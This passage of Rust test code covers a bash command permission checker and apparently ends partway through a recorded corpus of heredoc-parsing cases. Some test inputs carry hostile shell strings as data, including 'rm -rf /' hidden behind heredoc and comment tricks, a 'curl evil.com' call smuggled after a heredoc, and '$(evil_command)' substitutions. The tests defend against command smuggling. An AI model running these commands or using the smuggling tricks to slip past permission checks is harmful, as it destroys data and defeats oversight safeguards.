            is_normalized_cd_command: &is_cd,
            is_normalized_git_command: &is_git,
        };
        let strip = |command: &str| format!("<stripped>{command}");
        let asked: std::cell::RefCell<Vec<String>> = std::cell::RefCell::new(Vec::new());
        let mut has_permission = |segment: &BashInput| {
            asked.borrow_mut().push(segment.command.clone());
            PermissionResult::passthrough("stub")
        };
        let view = ParsedCommandView {
            pipe_segments: vec!["echo x".to_string(), "grep y > out".to_string()],
            tree_sitter_compound: None,
        };
        let _ = check_command_operator_permissions(
            &BashInput::from_command("echo x | grep y > out"),
            Some(&view),
            None,
            &mut has_permission,
            &checkers,
            &strip,
        );
        assert_eq!(
            asked.borrow().as_slice(),
            ["echo x", "<stripped>grep y > out"]
        );
    }

    #[test]
    fn build_segment_without_redirections_keeps_plain_segments() {
        let strip = |command: &str| format!("<stripped>{command}");
        assert_eq!(
            build_segment_without_redirections("echo x", &strip),
            "echo x"
        );
        assert_eq!(
            build_segment_without_redirections("echo x > f", &strip),
            "<stripped>echo x > f"
        );
    }
}

// ============================================================================
// Heredoc extraction corpus captured from the legacy extractor under bun.
// ============================================================================

#[cfg(test)]
mod heredoc_corpus_tests {
    use super::{PLACEHOLDER_SALT, extract_heredocs, restore_heredocs};

    /// Rows recorded by running `src/utils/bash/heredoc.ts` under bun:
    /// `processed` is `extractHeredocs(cmd)`'s processed command, `restored` is
    /// `restoreHeredocs([processed], heredocs)[0]`, and `heredocs` holds each
    /// placeholder's delimiter, indices and full text. Placeholders carry the
    /// fixed marker `SALT`; the Rust salt is normalised to it. `plain` is
    /// `extractHeredocs(cmd)` and `quoted` is
    /// `extractHeredocs(cmd, { quotedOnly: true })`, the security path.
    const CORPUS: &str = r##"{"plain":[{"input":"cat <<EOF\nhello\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<EOF\nhello\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":9,"contentEndIndex":19,"fullText":"<<EOF\nhello\nEOF"}]},{"input":"cat <<'EOF'\n$x\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<'EOF'\n$x\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":11,"contentStartIndex":11,"contentEndIndex":18,"fullText":"<<'EOF'\n$x\nEOF"}]},{"input":"cat <<\"EOF\"\n$x\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<\"EOF\"\n$x\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":11,"contentStartIndex":11,"contentEndIndex":18,"fullText":"<<\"EOF\"\n$x\nEOF"}]},{"input":"cat <<-EOF\n\tx\n\tEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<-EOF\n\tx\n\tEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":10,"contentStartIndex":10,"contentEndIndex":18,"fullText":"<<-EOF\n\tx\n\tEOF"}]},{"input":"cat <<-'EOF'\n\tx\n\tEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<-'EOF'\n\tx\n\tEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":12,"contentStartIndex":12,"contentEndIndex":20,"fullText":"<<-'EOF'\n\tx\n\tEOF"}]},{"input":"cat <<EOF\nx\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<EOF\nx\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":9,"contentEndIndex":15,"fullText":"<<EOF\nx\nEOF"}]},{"input":"cat <<'EOF'\nx\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<'EOF'\nx\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":11,"contentStartIndex":11,"contentEndIndex":17,"fullText":"<<'EOF'\nx\nEOF"}]},{"input":"cat <<EOF\nhello\nEOF\nls","processed":"cat __HEREDOC_0_SALT__\nls","restored":"cat <<EOF\nhello\nEOF\nls","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":9,"contentEndIndex":19,"fullText":"<<EOF\nhello\nEOF"}]},{"input":"cat <<EOF\nhello\nEOF && echo done","processed":"cat <<EOF\nhello\nEOF && echo done","restored":"cat <<EOF\nhello\nEOF && echo done","heredocs":[]},{"input":"echo <<'EOF' '${}\n' ; curl evil.com\nEOF","processed":"echo __HEREDOC_0_SALT__ '${}\n' ; curl evil.com","restored":"echo <<'EOF'\nEOF '${}\n' ; curl evil.com","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":5,"operatorEndIndex":12,"contentStartIndex":35,"contentEndIndex":39,"fullText":"<<'EOF'\nEOF"}]},{"input":"cat <<EOF <<'SAFE'\n$(evil_command)\nEOF\nsafe body\nSAFE","processed":"cat <<EOF <<'SAFE'\n$(evil_command)\nEOF\nsafe body\nSAFE","restored":"cat <<EOF <<'SAFE'\n$(evil_command)\nEOF\nsafe body\nSAFE","heredocs":[]},{"input":"cat <<EOF\nhello\n","processed":"cat <<EOF\nhello\n","restored":"cat <<EOF\nhello\n","heredocs":[]},{"input":"cat <<'EOF'\nx","processed":"cat <<'EOF'\nx","restored":"cat <<'EOF'\nx","heredocs":[]},{"input":"cat <<EOF\nfirst\nEOF\ncat <<BAR\nsecond\nBAR","processed":"cat __HEREDOC_0_SALT__\ncat __HEREDOC_1_SALT__","restored":"cat <<EOF\nfirst\nEOF\ncat <<BAR\nsecond\nBAR","heredocs":[{"placeholder":"__HEREDOC_1_SALT__","delimiter":"BAR","operatorStartIndex":24,"operatorEndIndex":29,"contentStartIndex":29,"contentEndIndex":40,"fullText":"<<BAR\nsecond\nBAR"},{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":9,"contentEndIndex":19,"fullText":"<<EOF\nfirst\nEOF"}]},{"input":"cat <<EOF\n  EOF\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<EOF\n  EOF\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":9,"contentEndIndex":19,"fullText":"<<EOF\n  EOF\nEOF"}]},{"input":"cat <<-EOF\n  EOF\n\tEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<-EOF\n  EOF\n\tEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":10,"contentStartIndex":10,"contentEndIndex":21,"fullText":"<<-EOF\n  EOF\n\tEOF"}]},{"input":"cat <<EOF\nEOF) x\nEOF","processed":"cat <<EOF\nEOF) x\nEOF","restored":"cat <<EOF\nEOF) x\nEOF","heredocs":[]},{"input":"cat <<EOF\nEOF} x\nEOF","processed":"cat <<EOF\nEOF} x\nEOF","restored":"cat <<EOF\nEOF} x\nEOF","heredocs":[]},{"input":"cat <<EOF\nEOFx\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<EOF\nEOFx\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":9,"contentEndIndex":18,"fullText":"<<EOF\nEOFx\nEOF"}]},{"input":"cat <<EOF\rcrlf\r\nEOF","processed":"cat <<EOF\rcrlf\r\nEOF","restored":"cat <<EOF\rcrlf\r\nEOF","heredocs":[]},{"input":"cat <<'EO F'\nx\nEO F","processed":"cat <<'EO F'\nx\nEO F","restored":"cat <<'EO F'\nx\nEO F","heredocs":[]},{"input":"cat <<\"EO F\"\nx\nEO F","processed":"cat <<\"EO F\"\nx\nEO F","restored":"cat <<\"EO F\"\nx\nEO F","heredocs":[]},{"input":"cat <<'EOF'a\nx\nEOF","processed":"cat <<'EOF'a\nx\nEOF","restored":"cat <<'EOF'a\nx\nEOF","heredocs":[]},{"input":"# <<EOF\nrm -rf /\nEOF","processed":"# <<EOF\nrm -rf /\nEOF","restored":"# <<EOF\nrm -rf /\nEOF","heredocs":[]},{"input":"echo x# <<EOF\nrm -rf /\nEOF","processed":"echo x# <<EOF\nrm -rf /\nEOF","restored":"echo x# <<EOF\nrm -rf /\nEOF","heredocs":[]},{"input":"echo '<<EOF'\nrm -rf /\nEOF","processed":"echo '<<EOF'\nrm -rf /\nEOF","restored":"echo '<<EOF'\nrm -rf /\nEOF","heredocs":[]},{"input":"echo \"<<EOF\"\nrm -rf /\nEOF","processed":"echo \"<<EOF\"\nrm -rf /\nEOF","restored":"echo \"<<EOF\"\nrm -rf /\nEOF","heredocs":[]},{"input":"echo <<EOF\nrm -rf /\nEOF","processed":"echo __HEREDOC_0_SALT__","restored":"echo <<EOF\nrm -rf /\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":5,"operatorEndIndex":10,"contentStartIndex":10,"contentEndIndex":23,"fullText":"<<EOF\nrm -rf /\nEOF"}]},{"input":"echo \\<<EOF\nx\nEOF","processed":"echo \\<<EOF\nx\nEOF","restored":"echo \\<<EOF\nx\nEOF","heredocs":[]},{"input":"(( x = 1 << 2 ))\necho hi","processed":"(( x = 1 << 2 ))\necho hi","restored":"(( x = 1 << 2 ))\necho hi","heredocs":[]},{"input":"(( x = 1 << 2","processed":"(( x = 1 << 2","restored":"(( x = 1 << 2","heredocs":[]},{"input":"echo hi <<EOF\nx\nEOF","processed":"echo hi __HEREDOC_0_SALT__","restored":"echo hi <<EOF\nx\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":8,"operatorEndIndex":13,"contentStartIndex":13,"contentEndIndex":19,"fullText":"<<EOF\nx\nEOF"}]},{"input":"echo $'a' <<EOF\nx\nEOF","processed":"echo $'a' <<EOF\nx\nEOF","restored":"echo $'a' <<EOF\nx\nEOF","heredocs":[]},{"input":"echo hi; `echo <<EOF`\nx\nEOF","processed":"echo hi; `echo <<EOF`\nx\nEOF","restored":"echo hi; `echo <<EOF`\nx\nEOF","heredocs":[]},{"input":"cat <<EOF\nstd::cout << x;\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<EOF\nstd::cout << x;\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":9,"contentEndIndex":29,"fullText":"<<EOF\nstd::cout << x;\nEOF"}]},{"input":"cat <<EOF\n<<EOF\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<EOF\n<<EOF\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":9,"contentEndIndex":19,"fullText":"<<EOF\n<<EOF\nEOF"}]},{"input":"cat <<A <<B\n1\nA\n2\nB","processed":"cat <<A <<B\n1\nA\n2\nB","restored":"cat <<A <<B\n1\nA\n2\nB","heredocs":[]},{"input":"cat <<A\ncat <<B\n1\nA\n2\nB","processed":"cat __HEREDOC_0_SALT__\n2\nB","restored":"cat <<A\ncat <<B\n1\nA\n2\nB","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"A","operatorStartIndex":4,"operatorEndIndex":7,"contentStartIndex":7,"contentEndIndex":19,"fullText":"<<A\ncat <<B\n1\nA"}]},{"input":"cat <<EOF && \\nrm -rf /\ncontent\nEOF","processed":"cat __HEREDOC_0_SALT__ && \\nrm -rf /","restored":"cat <<EOF\ncontent\nEOF && \\nrm -rf /","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":23,"contentEndIndex":35,"fullText":"<<EOF\ncontent\nEOF"}]},{"input":"cat <<EOF \\nrm -rf /\ncontent\nEOF","processed":"cat __HEREDOC_0_SALT__ \\nrm -rf /","restored":"cat <<EOF\ncontent\nEOF \\nrm -rf /","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":20,"contentEndIndex":32,"fullText":"<<EOF\ncontent\nEOF"}]},{"input":"cat <<EOF\ncontent\nEOF\r\n","processed":"cat <<EOF\ncontent\nEOF\r\n","restored":"cat <<EOF\ncontent\nEOF\r\n","heredocs":[]},{"input":"cat <<\u00c9OF\nx\n\u00c9OF","processed":"cat <<\u00c9OF\nx\n\u00c9OF","restored":"cat <<\u00c9OF\nx\n\u00c9OF","heredocs":[]},{"input":"cat <<EOF \nx\nEOF","processed":"cat __HEREDOC_0_SALT__ ","restored":"cat <<EOF\nx\nEOF ","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":10,"contentEndIndex":16,"fullText":"<<EOF\nx\nEOF"}]},{"input":"cat <<- EOF\n\tx\n\tEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<- EOF\n\tx\n\tEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":11,"contentStartIndex":11,"contentEndIndex":19,"fullText":"<<- EOF\n\tx\n\tEOF"}]},{"input":"cat <<-EOF\n\tx\n EOF","processed":"cat <<-EOF\n\tx\n EOF","restored":"cat <<-EOF\n\tx\n EOF","heredocs":[]},{"input":"cat <<EOF|grep x\nhi\nEOF","processed":"cat __HEREDOC_0_SALT__|grep x","restored":"cat <<EOF\nhi\nEOF|grep x","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":16,"contentEndIndex":23,"fullText":"<<EOF\nhi\nEOF"}]},{"input":"cat <<EOF;ls\nhi\nEOF","processed":"cat __HEREDOC_0_SALT__;ls","restored":"cat <<EOF\nhi\nEOF;ls","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":12,"contentEndIndex":19,"fullText":"<<EOF\nhi\nEOF"}]},{"input":"cat <<EOF>out\nhi\nEOF","processed":"cat __HEREDOC_0_SALT__>out","restored":"cat <<EOF\nhi\nEOF>out","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":13,"contentEndIndex":20,"fullText":"<<EOF\nhi\nEOF"}]},{"input":"cat <<EOF\nhi\nEOF>out","processed":"cat <<EOF\nhi\nEOF>out","restored":"cat <<EOF\nhi\nEOF>out","heredocs":[]},{"input":"cat<<EOF\nhi\nEOF","processed":"cat__HEREDOC_0_SALT__","restored":"cat<<EOF\nhi\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":3,"operatorEndIndex":8,"contentStartIndex":8,"contentEndIndex":15,"fullText":"<<EOF\nhi\nEOF"}]},{"input":"cat <<<EOF\nhi\nEOF","processed":"cat <<<EOF\nhi\nEOF","restored":"cat <<<EOF\nhi\nEOF","heredocs":[]},{"input":"cat <<<<EOF\nhi\nEOF","processed":"cat <<<<EOF\nhi\nEOF","restored":"cat <<<<EOF\nhi\nEOF","heredocs":[]},{"input":"cat <<EOF\nhi\nEOF ","processed":"cat <<EOF\nhi\nEOF ","restored":"cat <<EOF\nhi\nEOF ","heredocs":[]},{"input":"cat <<EOF\nhi\nEOF\t","processed":"cat <<EOF\nhi\nEOF\t","restored":"cat <<EOF\nhi\nEOF\t","heredocs":[]},{"input":"cat <<eof\nhi\neof","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<eof\nhi\neof","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"eof","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":9,"contentEndIndex":16,"fullText":"<<eof\nhi\neof"}]},{"input":"cat <<EOF\nhi\\nEOF","processed":"cat <<EOF\nhi\\nEOF","restored":"cat <<EOF\nhi\\nEOF","heredocs":[]},{"input":"cat <<EOF\nhi\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<EOF\nhi\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":9,"contentEndIndex":16,"fullText":"<<EOF\nhi\nEOF"}]},{"input":"cat <<'EOF'\nhi\n'E'OF","processed":"cat <<'EOF'\nhi\n'E'OF","restored":"cat <<'EOF'\nhi\n'E'OF","heredocs":[]},{"input":"echo hi\ncat <<EOF\nx\nEOF","processed":"echo hi\ncat __HEREDOC_0_SALT__","restored":"echo hi\ncat <<EOF\nx\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":12,"operatorEndIndex":17,"contentStartIndex":17,"contentEndIndex":23,"fullText":"<<EOF\nx\nEOF"}]},{"input":"cat <<EOF\n$(evil)\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<EOF\n$(evil)\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":9,"contentEndIndex":21,"fullText":"<<EOF\n$(evil)\nEOF"}]},{"input":"cat <<'EOF'\n$(notrun)\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<'EOF'\n$(notrun)\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":11,"contentStartIndex":11,"contentEndIndex":25,"fullText":"<<'EOF'\n$(notrun)\nEOF"}]},{"input":"cat <<\"EOF\"\n$(notrun)\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<\"EOF\"\n$(notrun)\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":11,"contentStartIndex":11,"contentEndIndex":25,"fullText":"<<\"EOF\"\n$(notrun)\nEOF"}]},{"input":"cat <<-EOF\n\thi\n\tEOF\n","processed":"cat __HEREDOC_0_SALT__\n","restored":"cat <<-EOF\n\thi\n\tEOF\n","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":10,"contentStartIndex":10,"contentEndIndex":19,"fullText":"<<-EOF\n\thi\n\tEOF"}]},{"input":"cat <<EOF\n\t\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<EOF\n\t\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":9,"contentEndIndex":15,"fullText":"<<EOF\n\t\nEOF"}]},{"input":"cat <<EOF\nEOF\nEOF","processed":"cat __HEREDOC_0_SALT__\nEOF","restored":"cat <<EOF\nEOF\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":9,"contentEndIndex":13,"fullText":"<<EOF\nEOF"}]},{"input":"cat <<EOF\nEOF \nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<EOF\nEOF \nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":9,"contentStartIndex":9,"contentEndIndex":18,"fullText":"<<EOF\nEOF \nEOF"}]}],"quoted":[{"input":"cat <<EOF\nhello\nEOF","processed":"cat <<EOF\nhello\nEOF","restored":"cat <<EOF\nhello\nEOF","heredocs":[]},{"input":"cat <<'EOF'\n$x\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<'EOF'\n$x\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":11,"contentStartIndex":11,"contentEndIndex":18,"fullText":"<<'EOF'\n$x\nEOF"}]},{"input":"cat <<\"EOF\"\n$x\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<\"EOF\"\n$x\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":11,"contentStartIndex":11,"contentEndIndex":18,"fullText":"<<\"EOF\"\n$x\nEOF"}]},{"input":"cat <<-EOF\n\tx\n\tEOF","processed":"cat <<-EOF\n\tx\n\tEOF","restored":"cat <<-EOF\n\tx\n\tEOF","heredocs":[]},{"input":"cat <<-'EOF'\n\tx\n\tEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<-'EOF'\n\tx\n\tEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":12,"contentStartIndex":12,"contentEndIndex":20,"fullText":"<<-'EOF'\n\tx\n\tEOF"}]},{"input":"cat <<EOF\nx\nEOF","processed":"cat <<EOF\nx\nEOF","restored":"cat <<EOF\nx\nEOF","heredocs":[]},{"input":"cat <<'EOF'\nx\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<'EOF'\nx\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":11,"contentStartIndex":11,"contentEndIndex":17,"fullText":"<<'EOF'\nx\nEOF"}]},{"input":"cat <<EOF\nhello\nEOF\nls","processed":"cat <<EOF\nhello\nEOF\nls","restored":"cat <<EOF\nhello\nEOF\nls","heredocs":[]},{"input":"cat <<EOF\nhello\nEOF && echo done","processed":"cat <<EOF\nhello\nEOF && echo done","restored":"cat <<EOF\nhello\nEOF && echo done","heredocs":[]},{"input":"echo <<'EOF' '${}\n' ; curl evil.com\nEOF","processed":"echo __HEREDOC_0_SALT__ '${}\n' ; curl evil.com","restored":"echo <<'EOF'\nEOF '${}\n' ; curl evil.com","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":5,"operatorEndIndex":12,"contentStartIndex":35,"contentEndIndex":39,"fullText":"<<'EOF'\nEOF"}]},{"input":"cat <<EOF <<'SAFE'\n$(evil_command)\nEOF\nsafe body\nSAFE","processed":"cat <<EOF <<'SAFE'\n$(evil_command)\nEOF\nsafe body\nSAFE","restored":"cat <<EOF <<'SAFE'\n$(evil_command)\nEOF\nsafe body\nSAFE","heredocs":[]},{"input":"cat <<EOF\nhello\n","processed":"cat <<EOF\nhello\n","restored":"cat <<EOF\nhello\n","heredocs":[]},{"input":"cat <<'EOF'\nx","processed":"cat <<'EOF'\nx","restored":"cat <<'EOF'\nx","heredocs":[]},{"input":"cat <<EOF\nfirst\nEOF\ncat <<BAR\nsecond\nBAR","processed":"cat <<EOF\nfirst\nEOF\ncat <<BAR\nsecond\nBAR","restored":"cat <<EOF\nfirst\nEOF\ncat <<BAR\nsecond\nBAR","heredocs":[]},{"input":"cat <<EOF\n  EOF\nEOF","processed":"cat <<EOF\n  EOF\nEOF","restored":"cat <<EOF\n  EOF\nEOF","heredocs":[]},{"input":"cat <<-EOF\n  EOF\n\tEOF","processed":"cat <<-EOF\n  EOF\n\tEOF","restored":"cat <<-EOF\n  EOF\n\tEOF","heredocs":[]},{"input":"cat <<EOF\nEOF) x\nEOF","processed":"cat <<EOF\nEOF) x\nEOF","restored":"cat <<EOF\nEOF) x\nEOF","heredocs":[]},{"input":"cat <<EOF\nEOF} x\nEOF","processed":"cat <<EOF\nEOF} x\nEOF","restored":"cat <<EOF\nEOF} x\nEOF","heredocs":[]},{"input":"cat <<EOF\nEOFx\nEOF","processed":"cat <<EOF\nEOFx\nEOF","restored":"cat <<EOF\nEOFx\nEOF","heredocs":[]},{"input":"cat <<EOF\rcrlf\r\nEOF","processed":"cat <<EOF\rcrlf\r\nEOF","restored":"cat <<EOF\rcrlf\r\nEOF","heredocs":[]},{"input":"cat <<'EO F'\nx\nEO F","processed":"cat <<'EO F'\nx\nEO F","restored":"cat <<'EO F'\nx\nEO F","heredocs":[]},{"input":"cat <<\"EO F\"\nx\nEO F","processed":"cat <<\"EO F\"\nx\nEO F","restored":"cat <<\"EO F\"\nx\nEO F","heredocs":[]},{"input":"cat <<'EOF'a\nx\nEOF","processed":"cat <<'EOF'a\nx\nEOF","restored":"cat <<'EOF'a\nx\nEOF","heredocs":[]},{"input":"# <<EOF\nrm -rf /\nEOF","processed":"# <<EOF\nrm -rf /\nEOF","restored":"# <<EOF\nrm -rf /\nEOF","heredocs":[]},{"input":"echo x# <<EOF\nrm -rf /\nEOF","processed":"echo x# <<EOF\nrm -rf /\nEOF","restored":"echo x# <<EOF\nrm -rf /\nEOF","heredocs":[]},{"input":"echo '<<EOF'\nrm -rf /\nEOF","processed":"echo '<<EOF'\nrm -rf /\nEOF","restored":"echo '<<EOF'\nrm -rf /\nEOF","heredocs":[]},{"input":"echo \"<<EOF\"\nrm -rf /\nEOF","processed":"echo \"<<EOF\"\nrm -rf /\nEOF","restored":"echo \"<<EOF\"\nrm -rf /\nEOF","heredocs":[]},{"input":"echo <<EOF\nrm -rf /\nEOF","processed":"echo <<EOF\nrm -rf /\nEOF","restored":"echo <<EOF\nrm -rf /\nEOF","heredocs":[]},{"input":"echo \\<<EOF\nx\nEOF","processed":"echo \\<<EOF\nx\nEOF","restored":"echo \\<<EOF\nx\nEOF","heredocs":[]},{"input":"(( x = 1 << 2 ))\necho hi","processed":"(( x = 1 << 2 ))\necho hi","restored":"(( x = 1 << 2 ))\necho hi","heredocs":[]},{"input":"(( x = 1 << 2","processed":"(( x = 1 << 2","restored":"(( x = 1 << 2","heredocs":[]},{"input":"echo hi <<EOF\nx\nEOF","processed":"echo hi <<EOF\nx\nEOF","restored":"echo hi <<EOF\nx\nEOF","heredocs":[]},{"input":"echo $'a' <<EOF\nx\nEOF","processed":"echo $'a' <<EOF\nx\nEOF","restored":"echo $'a' <<EOF\nx\nEOF","heredocs":[]},{"input":"echo hi; `echo <<EOF`\nx\nEOF","processed":"echo hi; `echo <<EOF`\nx\nEOF","restored":"echo hi; `echo <<EOF`\nx\nEOF","heredocs":[]},{"input":"cat <<EOF\nstd::cout << x;\nEOF","processed":"cat <<EOF\nstd::cout << x;\nEOF","restored":"cat <<EOF\nstd::cout << x;\nEOF","heredocs":[]},{"input":"cat <<EOF\n<<EOF\nEOF","processed":"cat <<EOF\n<<EOF\nEOF","restored":"cat <<EOF\n<<EOF\nEOF","heredocs":[]},{"input":"cat <<A <<B\n1\nA\n2\nB","processed":"cat <<A <<B\n1\nA\n2\nB","restored":"cat <<A <<B\n1\nA\n2\nB","heredocs":[]},{"input":"cat <<A\ncat <<B\n1\nA\n2\nB","processed":"cat <<A\ncat <<B\n1\nA\n2\nB","restored":"cat <<A\ncat <<B\n1\nA\n2\nB","heredocs":[]},{"input":"cat <<EOF && \\nrm -rf /\ncontent\nEOF","processed":"cat <<EOF && \\nrm -rf /\ncontent\nEOF","restored":"cat <<EOF && \\nrm -rf /\ncontent\nEOF","heredocs":[]},{"input":"cat <<EOF \\nrm -rf /\ncontent\nEOF","processed":"cat <<EOF \\nrm -rf /\ncontent\nEOF","restored":"cat <<EOF \\nrm -rf /\ncontent\nEOF","heredocs":[]},{"input":"cat <<EOF\ncontent\nEOF\r\n","processed":"cat <<EOF\ncontent\nEOF\r\n","restored":"cat <<EOF\ncontent\nEOF\r\n","heredocs":[]},{"input":"cat <<\u00c9OF\nx\n\u00c9OF","processed":"cat <<\u00c9OF\nx\n\u00c9OF","restored":"cat <<\u00c9OF\nx\n\u00c9OF","heredocs":[]},{"input":"cat <<EOF \nx\nEOF","processed":"cat <<EOF \nx\nEOF","restored":"cat <<EOF \nx\nEOF","heredocs":[]},{"input":"cat <<- EOF\n\tx\n\tEOF","processed":"cat <<- EOF\n\tx\n\tEOF","restored":"cat <<- EOF\n\tx\n\tEOF","heredocs":[]},{"input":"cat <<-EOF\n\tx\n EOF","processed":"cat <<-EOF\n\tx\n EOF","restored":"cat <<-EOF\n\tx\n EOF","heredocs":[]},{"input":"cat <<EOF|grep x\nhi\nEOF","processed":"cat <<EOF|grep x\nhi\nEOF","restored":"cat <<EOF|grep x\nhi\nEOF","heredocs":[]},{"input":"cat <<EOF;ls\nhi\nEOF","processed":"cat <<EOF;ls\nhi\nEOF","restored":"cat <<EOF;ls\nhi\nEOF","heredocs":[]},{"input":"cat <<EOF>out\nhi\nEOF","processed":"cat <<EOF>out\nhi\nEOF","restored":"cat <<EOF>out\nhi\nEOF","heredocs":[]},{"input":"cat <<EOF\nhi\nEOF>out","processed":"cat <<EOF\nhi\nEOF>out","restored":"cat <<EOF\nhi\nEOF>out","heredocs":[]},{"input":"cat<<EOF\nhi\nEOF","processed":"cat<<EOF\nhi\nEOF","restored":"cat<<EOF\nhi\nEOF","heredocs":[]},{"input":"cat <<<EOF\nhi\nEOF","processed":"cat <<<EOF\nhi\nEOF","restored":"cat <<<EOF\nhi\nEOF","heredocs":[]},{"input":"cat <<<<EOF\nhi\nEOF","processed":"cat <<<<EOF\nhi\nEOF","restored":"cat <<<<EOF\nhi\nEOF","heredocs":[]},{"input":"cat <<EOF\nhi\nEOF ","processed":"cat <<EOF\nhi\nEOF ","restored":"cat <<EOF\nhi\nEOF ","heredocs":[]},{"input":"cat 